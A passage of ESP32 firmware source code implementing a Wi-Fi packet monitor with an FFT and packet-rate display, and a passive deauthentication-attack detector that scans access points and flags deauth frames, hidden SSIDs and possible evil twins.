    int bin = 1 + (col * ((FFT_N / 2) - 1)) / plotW;
    if (bin >= FFT_N / 2) bin = FFT_N / 2 - 1;
    int level = (int)(s_mag[bin] / s_attenuation);
    if (level > 127) level = 127;
    int barH = (level * barMax) / 127;
    if (level > 0 && barH < 1) barH = 1;
    if (barH > barMax) barH = barMax;
    if (barH > 0) {
      u8g2.drawVLine(plotX + col, specBottom - 2 - barH, barH);
    }
  }

  u8g2.setDrawColor(0);
  u8g2.drawBox(3, specTop + 1, 14, 7);
  u8g2.setDrawColor(1);
  u8g2.setFont(u8g2_font_4x6_tr);
  u8g2.drawStr(4, specTop + 7, "FFT");


  const int histTop = 76;
  const int histBottom = UI_CONTENT_BOTTOM - 2;
  const int histH = histBottom - histTop;
  drawPanelFrame(2, histTop, UI_W - 4, histH);

  uint16_t maxHist = 1;
  for (int i = 0; i < HIST_LEN; i++) {
    if (s_history[i] > maxHist) maxHist = s_history[i];
  }
  const int histBarMax = histH - 8;
  for (int col = 0; col < plotW && col < HIST_LEN; col++) {
    int idx = (s_histHead + HIST_LEN - 1 - col) % HIST_LEN;
    int level = s_history[idx];
    int barH = (level * histBarMax) / (int)maxHist;
    if (level > 0 && barH < 1) barH = 1;
    if (barH > histBarMax) barH = histBarMax;
    if (barH > 0) {
      u8g2.drawVLine(plotX + (plotW - 1 - col), histBottom - 2 - barH, barH);
    }
  }
  u8g2.setDrawColor(0);
  u8g2.drawBox(3, histTop + 1, 18, 7);
  u8g2.setDrawColor(1);
  u8g2.setFont(u8g2_font_4x6_tr);
  u8g2.drawStr(4, histTop + 7, "RATE");

  drawScreenFooter("L/R channel  FFT+rate");
  displayFlushThrottled(80);
}

void ptmSetup() {
  memset(s_history, 0, sizeof(s_history));
  memset(s_sampleBuf, 0, sizeof(s_sampleBuf));
  memset(s_mag, 0, sizeof(s_mag));
  s_histHead = 0;
  s_pktCounter = 0;
  s_deauthCounter = 0;
  s_rssiSum = 0;
  s_attenuation = 10.0f;
  s_wifiReady = false;
  setNeoPixelColour("0");

  Preferences prefs;
  prefs.begin("packetmonitor32", true);
  s_channel = prefs.getUInt("channel", 1);
  prefs.end();
  if (s_channel < 1 || s_channel > (unsigned)MAX_CH) s_channel = 1;

  uiButtonsBegin();

  u8g2.clearBuffer();
  uiResetChrome();
  drawScreenHeader("Pkt Monitor", "INIT");
  u8g2.setFont(u8g2_font_6x10_tf);
  const char* msg = "Starting monitor...";
  u8g2.drawStr((UI_W - u8g2.getUTF8Width(msg)) / 2, 60, msg);
  drawScreenFooter("Please wait");
  displayFlush();

  ensureWifiMonitor();
}

void ptmLoop() {
  if (buttonExitPressed() || current_screen == 0) {
    ptmTeardown();
    return;
  }

  if (!s_wifiReady) {
    ensureWifiMonitor();
    if (!s_wifiReady) {
      delay(50);
      return;
    }
  }

  if (uiButtonEdge(BTN_PIN_LEFT)) {
    applyChannel(s_channel - 1);
  } else if (uiButtonEdge(BTN_PIN_RIGHT)) {
    applyChannel(s_channel + 1);
  }


  unsigned long microseconds = micros();
  for (int i = 0; i < FFT_N; i++) {
    s_sampleBuf[i] = (float)s_pktCounter * SAMPLE_GAIN;
    while ((micros() - microseconds) < SAMPLE_PERIOD_US) {

    }
    microseconds += SAMPLE_PERIOD_US;
  }

  computeSpectrum(s_sampleBuf, s_mag);

  noInterrupts();
  uint32_t pkts = s_pktCounter;
  uint32_t deauths = s_deauthCounter;
  int32_t rssiSum = s_rssiSum;
  s_pktCounter = 0;
  s_deauthCounter = 0;
  s_rssiSum = 0;
  interrupts();

  int rssiAvg = (pkts > 0) ? (int)(rssiSum / (int32_t)pkts) : 0;
  s_history[s_histHead] = (uint16_t)((pkts > 65535u) ? 65535u : pkts);
  s_histHead = (uint8_t)((s_histHead + 1) % HIST_LEN);

  drawUi(pkts, deauths, rssiAvg);


  int ledPct = (int)pkts;
  if (ledPct > 40) ledPct = 40;
  ledPct = (ledPct * 100) / 40;
  if (deauths > 0) setNeoPixelLevel(100, "orange");
  else setNeoPixelLevel(ledPct, "orange");


  esp_wifi_set_channel((uint8_t)s_channel, WIFI_SECOND_CHAN_NONE);
}

}

namespace DeauthDetect {

static constexpr int MAX_NETWORKS = 32;
static constexpr int MAX_SSID_LENGTH = 10;
static constexpr int TERM_CAP = 9;
static constexpr int TERM_W = 24;
static constexpr int LINE_H = 9;
static constexpr uint32_t LISTEN_MS = 5000;
static constexpr uint32_t SCAN_MS_PER_CH = 120;
static constexpr uint32_t HOP_MS = 220;

enum class DeauthPhase : uint8_t { Listen, Scanning };

static char s_term[TERM_CAP][TERM_W];
static uint8_t s_termCount = 0;
static bool s_dirty = true;

static int s_deauthCount[MAX_NETWORKS];
static char s_ssid[MAX_NETWORKS][MAX_SSID_LENGTH + 1];
static uint8_t s_mac[MAX_NETWORKS][6];
static uint8_t s_channel[MAX_NETWORKS];
static int8_t s_rssi[MAX_NETWORKS];
static volatile int s_knownCount = 0;

static volatile bool s_alertPending = false;
static volatile int s_alertIndex = -1;

static DeauthPhase s_phase = DeauthPhase::Scanning;
static bool s_asyncScanActive = false;
static bool s_scanBannerShown = false;
static bool s_stopScan = false;
static bool s_exitMode = false;
static bool s_active = false;
static unsigned long s_listenUntilMs = 0;
static unsigned long s_lastHop = 0;
static unsigned long s_lastUiMs = 0;
static uint8_t s_hopCh = 1;
static int s_hopIdx = 0;
static uint16_t s_totalAlerts = 0;
static unsigned long s_ledAlertUntil = 0;

static void termClear() {
  s_termCount = 0;
  for (int i = 0; i < TERM_CAP; i++) s_term[i][0] = '\0';
  s_dirty = true;
}

static void termPush(const char* text) {
  if (s_termCount >= TERM_CAP) {
    for (int i = 0; i < TERM_CAP - 1; i++) {
      memcpy(s_term[i], s_term[i + 1], TERM_W);
    }
    s_termCount = TERM_CAP - 1;
  }
  strncpy(s_term[s_termCount], text ? text : "", TERM_W - 1);
  s_term[s_termCount][TERM_W - 1] = '\0';

  u8g2.setFont(u8g2_font_5x7_tf);
  while (s_term[s_termCount][0] &&
         u8g2.getUTF8Width(s_term[s_termCount]) > (UI_W - 12)) {
    size_t n = strlen(s_term[s_termCount]);
    if (n <= 2) break;
    s_term[s_termCount][n - 1] = '\0';
  }
  s_termCount++;
  s_dirty = true;
}

static void IRAM_ATTR snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!s_active || s_exitMode) return;
  if (type != WIFI_PKT_MGMT) return;

  wifi_promiscuous_pkt_t* packet = (wifi_promiscuous_pkt_t*)buf;
  if (!packet || !packet->payload) return;


  if (packet->payload[0] != 0xC0) return;

  uint8_t senderMAC[6];
  memcpy(senderMAC, packet->payload + 10, 6);

  const int n = s_knownCount;
  for (int i = 0; i < n && i < MAX_NETWORKS; i++) {
    if (memcmp(senderMAC, s_mac[i], 6) == 0) {
      s_deauthCount[i]++;
      s_alertIndex = i;
      s_alertPending = true;
      break;
    }
  }
}

static void flushPendingAlert() {
  if (!s_alertPending) return;
  s_alertPending = false;
  const int i = s_alertIndex;
  if (i < 0 || i >= s_knownCount) return;

  s_totalAlerts++;
  char line[TERM_W];
  snprintf(line, sizeof(line), "[!] Deauth: %s", s_ssid[i]);
  termPush(line);
  snprintf(line, sizeof(line), "    x%d  CH%u", s_deauthCount[i], (unsigned)s_channel[i]);
  termPush(line);
  s_ledAlertUntil = millis() + 500;
  setNeoPixelColour("red");
}

static void abortAsyncScan() {
  if (s_asyncScanActive) {
    (void)esp_wifi_scan_stop();
    WiFi.scanDelete();
    s_asyncScanActive = false;
  }
}

static void beginListen() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(&snifferCallback);
  esp_wifi_set_promiscuous(true);
  s_phase = DeauthPhase::Listen;
  s_listenUntilMs = millis() + LISTEN_MS;
  s_lastHop = 0;
  s_dirty = true;
}

static void populateScanResults(int n) {
  if (n > MAX_NETWORKS) n = MAX_NETWORKS;
  int filled = 0;

  for (int i = 0; i < n; i++) {
    String full = WiFi.SSID(i);
    if (full.length() == 0) {
      strncpy(s_ssid[i], "(hidden)", MAX_SSID_LENGTH);
    } else {
      strncpy(s_ssid[i], full.c_str(), MAX_SSID_LENGTH);
    }
    s_ssid[i][MAX_SSID_LENGTH] = '\0';

    const uint8_t* bssid = WiFi.BSSID(i);
    if (bssid) memcpy(s_mac[i], bssid, 6);
    else memset(s_mac[i], 0, 6);

    int ch = WiFi.channel(i);
    if (ch < 1) ch = 1;
    if (ch > 14) ch = 14;
    s_channel[i] = (uint8_t)ch;
    s_rssi[i] = (int8_t)WiFi.RSSI(i);

    char line[TERM_W];
    snprintf(line, sizeof(line), "[+] %s CH%u %ddB",
             s_ssid[i], (unsigned)s_channel[i], (int)s_rssi[i]);
    termPush(line);
    filled++;

    if (s_exitMode || s_stopScan) break;
  }
  s_knownCount = filled;
}

static void analyzeNetworks(int n) {
  termPush("[*] Checking networks");
  if (n > MAX_NETWORKS) n = MAX_NETWORKS;


  for (int i = 0; i < n; i++) {
    if (s_exitMode) return;

    const bool isHidden = (WiFi.SSID(i).length() == 0);
    bool isDuplicate = false;
    if (!isHidden) {
      for (int j = 0; j < n; j++) {
        if (i == j) continue;
        if (WiFi.SSID(i) == WiFi.SSID(j) &&
            memcmp(s_mac[i], s_mac[j], 6) != 0) {
          isDuplicate = true;
          break;
        }
      }
    }

    char line[TERM_W];
    if (isHidden) {
      termPush("[!] Hidden SSID");
    }
    if (isDuplicate) {
      snprintf(line, sizeof(line), "[!] Twin: %s", s_ssid[i]);
      termPush(line);
    }
    if (s_channel[i] > 13) {
      snprintf(line, sizeof(line), "[!] Bad CH %u", (unsigned)s_channel[i]);
      termPush(line);
    }
    if (s_deauthCount[i] > 5) {
      snprintf(line, sizeof(line), "[!!!] HIGH %s x%d", s_ssid[i], s_deauthCount[i]);
      termPush(line);
    }
  }
}

static void stepScan() {
  if (s_stopScan) {
    beginListen();
    return;
  }

  if (!s_scanBannerShown) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    WiFi.scanDelete();
    termPush("[*] Scanning WiFi");
    s_scanBannerShown = true;
  }

  if (!s_asyncScanActive) {
    const int ret = WiFi.scanNetworks(true, true, false, SCAN_MS_PER_CH);
    if (ret == WIFI_SCAN_RUNNING) {
      s_asyncScanActive = true;
      return;
    }
    if (ret < 0) {
      s_scanBannerShown = false;
      beginListen();
      return;
    }
    populateScanResults(ret);
    if (!s_stopScan && ret > 0) analyzeNetworks(ret);
    s_scanBannerShown = false;
    beginListen();
    return;
  }

  const int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    return;
  }

  s_asyncScanActive = false;
  if (n < 0) {
    s_scanBannerShown = false;
    beginListen();
    return;
  }

  populateScanResults(n);
  if (!s_stopScan && n > 0) analyzeNetworks(n);
  s_scanBannerShown = false;
  beginListen();
}

static void stepListen() {

  unsigned long now = millis();
  if (now - s_lastHop >= HOP_MS) {
    s_lastHop = now;
    if (s_knownCount > 0) {
      if (s_hopIdx >= s_knownCount) s_hopIdx = 0;
      s_hopCh = s_channel[s_hopIdx++];
      if (s_hopCh < 1 || s_hopCh > 14) s_hopCh = 1;
    } else {
      s_hopCh = (s_hopCh >= 13) ? 1 : (uint8_t)(s_hopCh + 1);
    }
    esp_wifi_set_channel(s_hopCh, WIFI_SECOND_CHAN_NONE);
    s_dirty = true;
  }

  if (!s_stopScan && now >= s_listenUntilMs) {
    s_phase = DeauthPhase::Scanning;
    s_scanBannerShown = false;
    s_dirty = true;
  }
}

void deauthdetectTeardown() {
  abortAsyncScan();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.scanDelete();
  WiFi.disconnect();
  s_active = false;
  s_stopScan = false;
  s_exitMode = false;
  s_phase = DeauthPhase::Scanning;
  s_asyncScanActive = false;
  s_scanBannerShown = false;
  s_alertPending = false;
  s_alertIndex = -1;
}

static void drawUi() {
  u8g2.clearBuffer();
  uiResetChrome();

  const char* phase =
      s_stopScan ? "PAUSE" :
      (s_phase == DeauthPhase::Scanning ? "SCAN" : "LISTEN");
  drawScreenHeader("Deauth Det", phase);

  u8g2.setFont(u8g2_font_5x7_tf);
  char status[28];
  snprintf(status, sizeof(status), "APs %d  Alerts %u  CH%u",
           s_knownCount, (unsigned)s_totalAlerts, (unsigned)s_hopCh);
  u8g2.drawStr(4, UI_CONTENT_TOP + 8, status);


  u8g2.drawHLine(4, UI_CONTENT_TOP + 12, UI_W - 8);


  const int logY = UI_CONTENT_TOP + 22;
  const int maxBaseline = UI_CONTENT_BOTTOM - 2;
  const int maxLines = 1 + (maxBaseline - logY) / LINE_H;
  const int visible = (s_termCount < maxLines) ? s_termCount : maxLines;

  const int start = (s_termCount > visible) ? (s_termCount - visible) : 0;
  for (int i = 0; i < visible; i++) {
    const int y = logY + i * LINE_H;
    const char* t = s_term[start + i];

    if (t[0] == '[' && t[1] == '!') {
      u8g2.drawBox(4, y - 6, UI_W - 8, LINE_H - 2);
      u8g2.setDrawColor(0);
      u8g2.drawStr(6, y, t);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawStr(6, y, t);
    }
  }

  if (s_stopScan) {
    drawScreenFooter("SEL resume  EXIT leave");
  } else {
    drawScreenFooter("SEL pause  EXIT leave");
  }
  displayFlushThrottled(80);
  s_dirty = false;
}

void deauthdetectSetup() {
  esp_bt_controller_deinit();

  s_active = true;
  s_stopScan = false;
  s_exitMode = false;
  s_asyncScanActive = false;
  s_scanBannerShown = false;
  s_knownCount = 0;
  s_totalAlerts = 0;
  s_hopCh = 1;
  s_alertPending = false;
  s_alertIndex = -1;
  s_phase = DeauthPhase::Listen;
  s_listenUntilMs = millis() + 600;

  memset(s_deauthCount, 0, sizeof(s_deauthCount));
  memset(s_mac, 0, sizeof(s_mac));
  memset(s_channel, 0, sizeof(s_channel));
  memset(s_rssi, 0, sizeof(s_rssi));
  for (int i = 0; i < MAX_NETWORKS; i++) s_ssid[i][0] = '\0';
  termClear();

  uiButtonsBegin();

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  abortAsyncScan();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(80);

  termPush("[*] Deauth monitor");
  termPush("Scan then listen");
  drawUi();
  beginListen();
  setNeoPixelColour("orange");
}

void deauthdetectLoop() {
  if (buttonExitPressed() || current_screen == 0 || s_exitMode) {
    s_exitMode = true;
    deauthdetectTeardown();
    current_screen = 0;
    return;
  }

  unsigned long now = millis();
  if (uiButtonEdge(BUTTON_SELECT_PIN)) {
    s_stopScan = !s_stopScan;
    if (s_stopScan) {
      termPush("[!] Scan paused");

      if (s_phase == DeauthPhase::Scanning) {
        abortAsyncScan();
        beginListen();
      }
      s_listenUntilMs = now + 86400000UL;
    } else {
      termPush("[*] Scan resumed");
      s_listenUntilMs = now + 400;
      s_phase = DeauthPhase::Listen;
    }
  }

  flushPendingAlert();

  if (s_phase == DeauthPhase::Scanning) {
    stepScan();
  } else {
    stepListen();
  }

  flushPendingAlert();

  if (now >= s_ledAlertUntil) {
    setNeoPixelColour(s_stopScan ? "yellow" : "orange");
  }

  if (s_dirty || (now - s_lastUiMs) > 500) {
    drawUi();
    s_lastUiMs = millis();
  }
}

}
